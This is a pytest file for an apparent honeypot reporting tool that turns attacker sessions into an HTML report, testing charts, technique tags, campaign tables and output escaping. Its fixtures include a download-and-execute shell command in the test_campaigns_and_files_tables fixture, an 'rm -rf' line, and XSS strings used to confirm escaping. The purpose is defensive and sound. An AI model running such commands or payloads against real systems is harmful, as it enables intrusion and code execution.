import re
from html.parser import HTMLParser

from helpers import make_session

from honeylab.html import render
from honeylab.report import build_report


class Tags(HTMLParser):
    """Every start tag and attribute, to check what the page could load or run."""

    def __init__(self) -> None:
        super().__init__()
        self.tags: list[tuple[str, dict]] = []

    def handle_starttag(self, tag, attrs):
        self.tags.append((tag, dict(attrs)))


def parse(page: str) -> list[tuple[str, dict]]:
    parser = Tags()
    parser.feed(page)
    return parser.tags


def test_page_is_complete_and_self_contained():
    page = render(build_report([make_session(["uname -a"])]))
    tags = parse(page)
    names = {t for t, _ in tags}
    assert page.startswith("<!doctype html>") and {"html", "head", "body", "main"} <= names
    assert "script" not in names and "link" not in names and "img" not in names
    assert not re.search(r"\bon\w+\s*=", page)  # no inline event handlers
    assert "@import" not in page and "url(" not in page
    for tag, attrs in tags:
        assert "src" not in attrs, tag


def test_headline_numbers():
    page = render(build_report([make_session(["uname"], logins=[("root", "root", True)])]))
    assert '<div class="value">1</div><div class="label">sessions that logged in</div>' in page


def test_empty_report_renders():
    assert "No sessions yet." in render(build_report([]))


def test_title_is_escaped():
    page = render(build_report([]), title="<b>x</b>")
    assert "<b>x</b>" not in page and "&lt;b&gt;x&lt;/b&gt;" in page


def day_sessions():
    from datetime import timedelta

    from helpers import T0

    out = []
    for n, (day, protocol) in enumerate([(0, "ssh"), (0, "ssh"), (0, "telnet"), (2, "ssh")]):
        s = make_session()
        s.id, s.protocol = f"{n:012x}", protocol
        s.start = s.end = T0 + timedelta(days=day, minutes=n)
        out.append(s)
    return out


def test_day_chart_has_a_column_per_day_and_a_table():
    page = render(build_report(day_sessions()))
    assert "<h2>Sessions per day</h2>" in page
    assert page.count("<title>2026-") == 3  # one hover target per day, gap day included
    assert "<title>2026-12-01: 0 sessions (SSH 0, Telnet 0)</title>" in page
    assert "<td>2026-11-30</td><td class=num>3</td><td class=num>2</td><td class=num>1</td>" in page
    assert 'fill="var(--series-1)"' in page and 'fill="var(--series-2)"' in page
    assert "Unknown protocol" not in page  # third series only when present


def test_unknown_protocol_gets_the_third_slot():
    sessions = day_sessions()
    sessions[0].protocol = None
    page = render(build_report(sessions))
    assert 'fill="var(--series-3)"' in page and "Unknown protocol" in page


def test_nice_axis_maximum():
    from honeylab.html import _nice_max

    assert [_nice_max(v) for v in (0, 1, 3, 7, 12, 99, 101)] == [1, 1, 5, 10, 20, 100, 200]


def test_technique_bars():
    sessions = [
        make_session(["uname -a"], logins=[("root", "root", True)]),
        make_session(["uname -a; wget http://x/a"], logins=[("root", "root", True)]),
    ]
    sessions[1].id = "b" * 12
    page = render(build_report(sessions))
    assert (
        '<a href="https://attack.mitre.org/techniques/T1105/">T1105</a> Ingress Tool Transfer'
        in page
    )
    assert 'style="width:100.0%"' in page and 'style="width:50.0%"' in page
    assert "T1078 Valid Accounts: 2 sessions (100%)" in page


def test_no_techniques_message():
    assert "No technique was seen." in render(build_report([make_session()]))


def test_credentials_tables_escape_attacker_text():
    hostile = [("<script>alert(1)</script>", "pw\x1b[2J", False), ("root", "123456", False)]
    page = render(build_report([make_session(logins=hostile)]))
    assert "<h2>What they tried</h2>" in page
    assert "<script>" not in page and "&lt;script&gt;alert(1)&lt;/script&gt;" in page
    assert "\x1b" not in page  # no raw escape byte reaches the page
    assert "pw" + "\\" + "x1b[2J" in page  # it's shown as the four characters \x1b
    assert "<code>root / 123456</code></td><td class=num>1</td>" in page


def test_campaigns_and_files_tables():
    from helpers import T0

    from honeylab.sessions import Download

    script = ["cd /tmp; wget http://198.51.100.20/x; chmod +x x; ./x", "rm -rf x"]
    a, b = make_session(script), make_session(script)
    b.id, b.src_ip = "b" * 12, "198.51.100.9"
    a.downloads = b.downloads = [Download(T0, "http://198.51.100.20/x", "a" * 64)]
    page = render(build_report([a, b]))
    assert "<h2>Campaigns</h2>" in page and "<td>file + shape</td>" in page
    assert f"<code>{'a' * 64}</code></td><td class=num>2</td><td class=num>2</td>" in page


def test_no_campaigns_message():
    assert "No two sessions shared" in render(build_report([make_session()]))


def test_origins_only_when_looked_up():
    from test_origins import table

    s = make_session()
    s.src_ip = "203.0.113.7"
    assert "Where it came from" not in render(build_report([s]))
    page = render(build_report([s], table=table()))
    assert "<td>AS64502 EXAMPLE-CLOUD</td><td class=num>1</td>" in page
    assert "<td>CN</td>" in page and "203.0.113.7" not in page


def test_whole_page_passes_the_guard_with_hostile_logs():
    import json

    from test_no_addresses import SOURCES, events
    from test_origins import table

    from honeylab.events import parse_lines
    from honeylab.redact import find_addresses
    from honeylab.sessions import build_sessions

    raw = [json.dumps(e) for n, src in enumerate(SOURCES) for e in events(f"{n + 1:012x}", src, n)]
    hostile = json.loads(raw[2])
    hostile["username"] = '"><svg onload=alert(1)><script>x()</script>'
    raw[2] = json.dumps(hostile)
    page = render(build_report(build_sessions(parse_lines(raw)), table=table()))
    assert find_addresses(page) == []
    assert "script" not in {t for t, _ in parse(page)}
    assert "onload" not in {a for _, attrs in parse(page) for a in attrs}


def test_axis_ticks_are_whole_numbers():
    from honeylab.html import _nice_max, _ticks

    for value in range(1, 2000):
        top = _nice_max(value)
        assert top % _ticks(top) == 0, top
    assert [_ticks(t) for t in (1, 2, 5, 10, 20, 50)] == [1, 2, 5, 5, 5, 5]


def test_bar_list_items_are_marked_for_screen_readers():
    page = render(build_report([make_session(["uname -a"])]))
    tags = parse(page)
    assert any(a.get("role") == "list" for _, a in tags)
    assert sum(a.get("role") == "listitem" for _, a in tags) == 1
